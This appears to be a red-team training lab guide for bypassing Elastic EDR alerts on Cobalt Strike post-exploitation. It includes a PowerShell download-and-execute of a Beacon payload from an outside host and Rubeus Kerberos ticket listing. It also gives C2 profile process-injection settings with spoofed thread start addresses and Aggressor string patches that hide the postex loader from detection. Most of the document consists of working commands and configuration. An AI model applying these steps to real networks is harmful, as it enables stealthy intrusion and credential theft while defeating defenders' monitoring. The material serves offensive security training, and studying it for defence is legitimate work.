!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to analyse the EDR alerts for fork & run postex commands, and then bypass them using Crystal Kit.  The changes required for load-time and runtime evasions from the previous labs have been applied automatically.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

===

# Default Postex Loader

1. [ ] Launch Cobalt Strike and connect to the Team Server.
2. [ ] Generate a payload.
    1. **Payloads > Windows Stageless Payload**
    2. Listener: http
    3. Click **Generate**
    4. Save to *C:\Payloads\beacon_x64.exe*
3. [ ] Host the payload.
    1. **Site Management > Host File**
    2. File: +++C:\Payloads\beacon_x64.exe+++
    3. Local URI: +++/beacon_x64.exe+++
    4. Click **Launch**
4. [ ] Switch to @lab.VirtualMachine(lon-wkstn-1).SelectLink and login with +++@lab.VirtualMachine(lon-wkstn-1).Password+++.
5. [ ] Download and execute the payload.
 
	```powershell
    iwr -Uri "http://www.bleepincomputer.com/beacon_x64.exe" -OutFile "C:\Users\pchilds\Downloads\beacon_x64.exe"
    Start-Process -FilePath "C:\Users\pchilds\Downloads\beacon_x64.exe"
    ```

	> [!hint] As per the end of the previous lab, you shouldn't see any alerts.

11. [ ] Switch back to the @lab.VirtualMachine(attacker-desktop).SelectLink and interact with the Beacon.
12. [ ] Run the following postex command:
    
    ```beacon-nocolor
    execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe klist
    ```

6. [ ] Switch back to @lab.VirtualMachine(lon-wkstn-1).SelectLink and review the alerts in Kibana.
    1. +++https://10.10.120.200:5601+++.
    2. Username and password is +++elastic+++.

    > [!HELP] You should see candidates such as:
    >
    > 1. Suspicious Remote Memory Allocation
    > 2. Execution from Suspicious Stack Trailing Bytes
    > 3. Microsoft Common Language Runtime Loaded from Suspicious Memory

14. [ ] Close these alerts and switch back to the @lab.VirtualMachine(attacker-desktop).SelectLink.

===

# Modify C2 Profile

1. [ ] SSH into the Team Server VM if needed.
    1. +++ssh attacker@10.0.0.5+++
    2. The password is +++Passw0rd!+++.
    
3. [ ] Open the default profile.
    1. +++nano /opt/cobaltstrike/profiles/default.profile+++

4. [ ] Add the following **post-ex** and **process-inject** blocks:

	```profile-nocolor
    post-ex {
		set cleanup "true";
    }

    process-inject {
		set startrwx "false";
		set userwx "false";
		execute {
			ObfSetThreadContext "ntdll.dll!RtlUserThreadStart+0x2c";
			CreateRemoteThread "ntdll!TppWorkerThread+0x37e";
			SetThreadContext;
			RtlCreateUserThread;
		}
    }
    ```

5. [ ] Save the changes.

    > [!hint] **Ctrl+O** & **Ctrl+X**.

7. [ ] Restart the Docket container.
    1. +++sudo /usr/bin/docker restart cobaltstrike-cs-1+++

===

# Crystal Postex Loader

1. [ ] Open Crystal Kit in VSCode.
3. [ ] Open *postex > pico.spec*.
5. [ ] Uncomment the *addhook* command(s).
8. [ ] Save changes.
9. [ ] Open *crystalkit.cna*.
10. [ ] Add the following Aggressor to the **POSTEX_RDLL_GENERATE** hook (after the x86 warning):

	```aggressor
	$postex = strrep_pad ( $postex, "w/hr", "err" );
	$postex = strrep_pad ( $postex, "[-]", "[!]" );
	$postex = strrep_pad ( $postex, "ReflectiveLoader", "legitLoader" );
	$postex = strrep_pad ( $postex, "invokeassembly.x64.dll", "revokeassembly.x64.dll" );
	$postex = strrep_pad ( $postex, "powershell.x64.dll", "weakshell.x64.dll" );
	```

11. [ ] Save changes.

13. [ ] In the Cobalt Strike client, reload *crystalkit.cna*.

	> [!hint] The use of a custom postex loader doesn't require you to rebuild a whole new payload.

12. [ ] Interact with the same Beacon and run Rubeus again.

    ```beacon-nocolor
    execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe klist
    ```

14. [ ] Go to @lab.VirtualMachine(lon-wkstn-1).SelectLink and refresh the Elastic alerts.

	> [!hint] You shouldn't see any alerts, with the possible exception of *Windows.HackTool.Rubeus*. This is because the tool hasn't been modified to remove static signatures, like common strings.

<br />

> [!knowledge] In this lab, you have bypassed the EDR detections for suspicious remote memory allocations and CLR module loads using a custom postex loader.